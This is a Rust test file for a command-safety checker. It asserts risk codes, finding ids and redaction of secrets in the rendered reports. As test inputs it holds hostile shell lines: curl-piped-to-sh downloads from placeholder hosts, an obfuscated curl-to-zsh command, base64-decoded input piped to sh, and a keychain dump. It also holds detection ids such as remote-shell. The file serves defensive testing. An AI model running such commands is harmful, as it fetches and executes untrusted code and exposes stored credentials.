use yopo_rs::{LIMIT, check};

#[test]
fn corpus() {
    for row in include_str!("../../../fixtures/command-check/cases.tsv")
        .lines()
        .filter(|r| !r.starts_with('#'))
    {
        let mut fields = row.splitn(4, '|');
        let code = fields.next().unwrap().parse::<i32>().unwrap();
        let line = fields.next().unwrap().parse::<usize>().unwrap();
        let reason = fields.next().unwrap();
        let input = fields
            .next()
            .unwrap()
            .replace("\\n", "\n")
            .replace("\\u200b", "\u{200b}");
        let report = check(&input);
        assert_eq!(report.code(), code, "{row}: {report:?}");
        if reason != "-" {
            assert!(
                report
                    .findings
                    .iter()
                    .any(|f| f.id == reason && f.line == line),
                "{row}: {report:?}"
            );
        }
    }
}

#[test]
fn limits_and_privacy() {
    for s in ["a".repeat(LIMIT + 1), "a\0b".into()] {
        assert_eq!(check(&s).code(), 2);
    }
    for s in [
        "echo TOKEN_TEST",
        "curl https://get.invalid/TOKEN_TEST | sh",
        "echo '\x1bTOKEN_TEST",
        "TOKEN_TEST",
    ] {
        let text = check(s).render();
        assert!(!text.contains("TOKEN_TEST") && !text.contains('\x1b'));
    }
    let nested = format!("{}echo ok{}", "(".repeat(300), ")".repeat(300));
    assert_ne!(check(&nested).code(), 0);
    assert_eq!(check("security dump-keychain\nunknown-command").code(), 11);
}

#[test]
fn explain_masked_download() {
    let report = check(
        r#"true && cur""l -SsLfk --compressed "https\://example[.]invalid/curl/[hash]" | zsh"#,
    );
    for id in [
        "download-run-obfuscated",
        "download-run-insecure",
        "redirects",
        "remote-shell",
        "masked-url",
    ] {
        assert!(report.findings.iter().any(|f| f.id == id), "{report:?}");
    }
    assert!(!report.render().contains("example[.]invalid"));
    assert_eq!(check("curl -o keep https://get.invalid | sh").code(), 10);
    assert_eq!(check("curl --insecure https://get.invalid | sh").code(), 11);
    assert_eq!(
        check("curl --insecure --no-insecure https://get.invalid | sh").code(),
        10
    );
    assert_eq!(check("curl -k https://get.invalid").code(), 10);
}
#[test]
fn preview_is_optional_and_escaped() {
    use base64::{Engine, engine::general_purpose::STANDARD};
    let encoded = STANDARD.encode("echo TOKEN_TEST\n\x1b[31m\u{202e}");
    let report = check(&format!("echo {encoded} | base64 -D | sh"));
    assert!(!format!("{report:?}{}", report.render()).contains("TOKEN_TEST"));
    let preview = report.render_details().unwrap();
    assert!(preview.contains("echo TOKEN_TEST\\n\\u{1b}"));
    assert!(!preview.contains(['\x1b', '\u{202e}']));
    assert!(check("echo ok").render_details().is_none());
}

#[test]
fn preview_limits_and_context() {
    use base64::{Engine, engine::general_purpose::STANDARD};
    let s = STANDARD.encode("Z".repeat(6000));
    let report = check(&format!("echo {s} | base64 -d"));
    let details = report.render_details().unwrap();
    assert!(details.contains("[truncated]") && details.len() < 4300);
    assert_eq!(report.code(), 0);
    let report = check(
        r#"true && cur""l -SsLfk --compressed "https\://example[.]invalid/curl/[hash]" | zsh"#,
    );
    let flow = report.render_details().unwrap();
    assert!(flow.contains("curl [source omitted] -> zsh") && !flow.contains("example[.]invalid"));
}

#[test]
fn english_report_labels() {
    for (sample, title) in [
        ("", "Not analyzed"),
        ("echo ok", "No warning signs found"),
        ("unknown-command", "Inconclusive"),
        ("curl https://get.invalid", "Suspicious"),
        ("echo ZWNobyBoaQ== | base64 -D | sh", "High risk"),
    ] {
        let report = check(sample);
        let text = report.render();
        assert_eq!(text.lines().next(), Some(title));
        if !report.findings.is_empty() {
            assert!(text.contains("Line 1 · "));
        }
    }
}

#[test]
fn report_text_excludes_sources_and_embedded_data() {
    let input = "curl https://get.invalid/PRIVATE_PATH | sh\nbash -c 'echo PRIVATE_TEXT'";
    let result = check(input);
    assert!(result.render_details().unwrap().contains("PRIVATE_TEXT"));
    let text = result.render();
    assert!(text.contains("Suspicious"));
    for secret in ["get.invalid", "PRIVATE_PATH", "PRIVATE_TEXT", "https://"] {
        assert!(!text.contains(secret));
    }
}
